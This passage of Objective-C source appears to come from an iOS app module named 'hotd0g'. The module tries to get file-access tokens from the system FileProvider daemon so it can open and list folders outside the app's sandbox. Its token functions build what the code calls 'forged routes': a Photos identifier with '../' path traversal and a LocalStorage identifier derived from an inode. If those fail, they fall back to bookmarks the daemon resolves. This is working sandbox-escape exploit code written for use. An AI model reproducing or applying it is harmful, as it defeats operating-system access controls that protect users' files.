        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        wq_hd_release(parent);
        if (!next) return 0;
        curIno = next;
        curPath = nextPath;
        [lock lock];
        gHDKnownInodes[curPath] = @(curIno);
        [lock unlock];
    }
    return curIno;
}

static int64_t wq_hd_try_photos(NSString *canonical, NSString **outError)
{
    NSString *item = wq_hd_photos_item(canonical);
    if (!item) {
        if (outError) *outError = @"not a Pictures/Containers path";
        return -1;
    }
    int64_t handle = wq_hd_resolve_item(kPhotosProvider, @"", item, NULL);
    if (handle < 0) {
        if (outError) *outError = @"PhotosFileProvider refused";
        return handle;
    }
    if (!wq_hd_openable(canonical)) {
        if (outError) *outError = @"token didn't open the path";
        wq_hd_release(handle);
        return -5;
    }
    return handle;
}

static int64_t wq_hd_try_fid(NSString *canonical, NSString **outError)
{
    if (!wq_hotdog_supports(canonical)) {
        if (outError) *outError = @"unsupported path";
        return -1;
    }
    unsigned long long ino = wq_hd_inode(canonical);
    if (!ino) {
        if (outError) *outError = @"inode unknown";
        return -3;
    }
    int64_t handle = wq_hd_resolve_item(kLocalStorageProvider, @"",
                                        [NSString stringWithFormat:@"fid=%llu", ino], NULL);
    if (handle < 0) {
        if (outError) *outError = [NSString stringWithFormat:@"LocalStorage fid=%llu refused", ino];
        return handle;
    }
    if (!wq_hd_openable(canonical)) {
        if (outError) *outError = [NSString stringWithFormat:@"fid=%llu token didn't open the path", ino];
        wq_hd_release(handle);
        return -5;
    }
    return handle;
}

// The daemon can resolve a plain bookmark of a path it can reach even when we
// cannot make a FileProvider identifier for it.
static int64_t wq_hd_try_plain(NSString *canonical, NSString **outError)
{
    NSData *bm = nil;
    NSError *e = nil;
    if (!wq_hd_bookmark_for(canonical, &bm, &e) || !bm.length) {
        if (outError) *outError = [NSString stringWithFormat:@"bookmark failed (%@ %ld)", e.domain, (long)e.code];
        return -4;
    }
    NSData *scope = nil;
    NSString *path = nil;
    if (!wq_hd_resolve_bookmark(bm, &path, &scope, 8.0, outError)) return -4;
    int64_t handle = wq_hd_consume_scope(scope);
    if (handle < 0) {
        if (outError) *outError = @"token could not be consumed";
        return -5;
    }
    if (!wq_hd_openable(canonical)) {
        if (outError) *outError = @"plain bookmark token didn't open the path";
        wq_hd_release(handle);
        return -5;
    }
    return handle;
}

NSString *wq_hotdog_identity_problem(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    NSString *problem = gHDIdentityProblem;
    [lock unlock];
    return problem;
}

BOOL wq_hotdog_service_refused(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL refused = gHDServiceRefused;
    [lock unlock];
    return refused;
}

WQHotdogServiceState wq_hotdog_probe_service(NSTimeInterval *seconds, NSString **detail)
{
    if (seconds) *seconds = 0;
    if (detail) *detail = nil;
    wq_hd_load_frameworks();
    NSData *selfBM = nil;
    if (!wq_hd_bookmark_for(NSTemporaryDirectory() ?: NSHomeDirectory(), &selfBM, NULL) || !selfBM.length) {
        if (detail) *detail = @"could not bookmark the app's own folder";
        return WQHotdogServiceUnknown;
    }
    CFAbsoluteTime start = CFAbsoluteTimeGetCurrent();
    id connection = nil;
    NSString *error = nil;
    NSInteger code = 0;
    // A connection of its own, closed again: the one grants use is untouched.
    BOOL ok = wq_hd_probe_connection(NO, selfBM, &connection, NULL, &error, &code);
    // Not after a timeout: a second three-second wait says nothing new.
    if (!ok && code != -1001) ok = wq_hd_probe_connection(YES, selfBM, &connection, NULL, &error, &code);
    if (seconds) *seconds = CFAbsoluteTimeGetCurrent() - start;
    if (ok) {
        [(id<WQHDXPCConnection>)connection invalidate];
        return WQHotdogServiceAnswering;
    }
    if (detail) *detail = error;
    if (code == -1001) return WQHotdogServiceNotAnswering;
    if ([error hasPrefix:@"NSCocoaErrorDomain"] && (code == 4097 || code == 4099)) return WQHotdogServiceNotRunning;
    if ([error hasPrefix:@"NSPOSIXErrorDomain"] && code == EPERM) return WQHotdogServiceRefusing;
    return WQHotdogServiceUnknown;
}

BOOL wq_hotdog_available(void)
{
    NSRecursiveLock *lock = wq_hd_lock();
    [lock lock];
    BOOL connected = gHDConnected;
    [lock unlock];
    if (connected) return YES;
    NSString *error = nil;
    BOOL ok = wq_hd_connect(&error);
    return ok;
}

int64_t wq_hotdog_token(NSString *path)
{
    NSString *canonical = wq_hd_norm(path);
    if (!wq_hotdog_supports(canonical)) return -1;
    if (wq_hd_path_recently_failed(canonical)) return -4;

    int64_t handle = -1;
    NSString *photosError = nil, *fidError = nil, *plainError = nil;
    if (!wq_hd_connect(NULL)) {
        wq_hd_note_failure(canonical);
        return -2;
    }
    // The forged routes (Photos "../", LocalStorage fid=) need a carrier. The
    // plain bookmark doesn't: on iOS 16/17 the daemon resolves it with no
    // carrier at all, so it is always tried. Without a carrier, skip the
    // forged routes instead of failing each one per folder (a device log on
    // iOS 27.0.1 showed 1,154 such failures with Prefer hotd0g).
    BOOL carrier = wq_hd_carrier(NULL, NULL);
    if (carrier) {
        handle = wq_hd_try_photos(canonical, &photosError);
        if (handle < 0) handle = wq_hd_try_fid(canonical, &fidError);
    } else {
        photosError = fidError = @"no carrier";
    }
    if (handle < 0) handle = wq_hd_try_plain(canonical, &plainError);

    if (handle >= 0) {
        wq_hd_set_status([NSString stringWithFormat:@"active (%@)", canonical.lastPathComponent ?: canonical]);
        // A resolved-path mismatch is not fatal (the token can cover the
        // parent); the openable check above is what decides.
        // One line per folder buried the rest of the Log (1,430 of 1,462
        // lines on an iPad listing): log the first grant, then a count.
        static NSUInteger granted;
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        NSUInteger count = ++granted;
        [lock unlock];
        NSString *route = carrier ? @"" : @" (plain bookmark, no carrier)";
        if (count == 1) wq_log(@"hotdog: granted %@%@", canonical, route);
        else if (count % 500 == 0) wq_log(@"hotdog: %lu folders granted (latest %@%@)", (unsigned long)count, canonical, route);
        return handle;
    }
    wq_hd_note_failure(canonical);
    NSString *detail = [NSString stringWithFormat:@"grant failed for %@ (photos=%@, fid=%@, plain=%@)",
                        canonical, photosError ?: @"skip", fidError ?: @"skip", plainError ?: @"skip"];
    if (!carrier) {
        // The same failure for every folder: log the first and then a count.
        static NSUInteger failedWithoutCarrier;
        NSRecursiveLock *lock = wq_hd_lock();
        [lock lock];
        NSUInteger count = ++failedWithoutCarrier;
        [lock unlock];
        wq_hd_set_status(WQLocalized(@"no FileProvider carrier, and the plain bookmark route is refused on this iOS version; choose a folder under On My iPhone in hotd0g Local Setup"));
        if (count == 1) wq_log(@"hotdog: %@", detail);
        else if (count % 500 == 0) wq_log(@"hotdog: %lu grants failed without a carrier (latest %@)", (unsigned long)count, canonical);
        return -4;
    }
    wq_hd_set_status(detail);
    wq_log(@"hotdog: %@", detail);
    return handle < 0 ? handle : -4;
}

NSArray<NSString *> *wq_hotdog_list_dir(NSString *path)
{
    NSString *canonical = wq_hd_norm(path);
    if (!wq_hotdog_supports(canonical)) return nil;
    int64_t handle = -1;
    DIR *dir = opendir(canonical.fileSystemRepresentation);
    if (!dir) {
        handle = wq_hotdog_token(canonical);
        if (handle < 0) return nil;
        dir = opendir(canonical.fileSystemRepresentation);
        if (!dir) { wq_hd_release(handle); return nil; }
    }
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    struct dirent *entry;
    while ((entry = readdir(dir))) {
        if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, "..")) continue;
        NSString *name = [NSString stringWithUTF8String:entry->d_name];
        if (name.length) [names addObject:name];
    }
    closedir(dir);
    if (handle >= 0) wq_hd_release(handle);
    return wq_hd_child_paths(canonical, names);
}

#else   // macOS / simulator: the regression fixtures only exercise the blob code.

BOOL wq_hotdog_entitled(void) { return NO; }

BOOL wq_hotdog_available(void) { return NO; }
BOOL wq_hotdog_service_refused(void) { return gHDServiceRefused; }
NSString *wq_hotdog_identity_problem(void) { return gHDIdentityProblem; }
WQHotdogServiceState wq_hotdog_probe_service(NSTimeInterval *seconds, NSString **detail)
{
    if (seconds) *seconds = 0;
    if (detail) *detail = @"not on a device";
    return WQHotdogServiceUnknown;
}

int64_t wq_hotdog_token(NSString *path) { (void)path; return -2; }

NSArray<NSString *> *wq_hotdog_list_dir(NSString *path) { (void)path; return nil; }

#endif
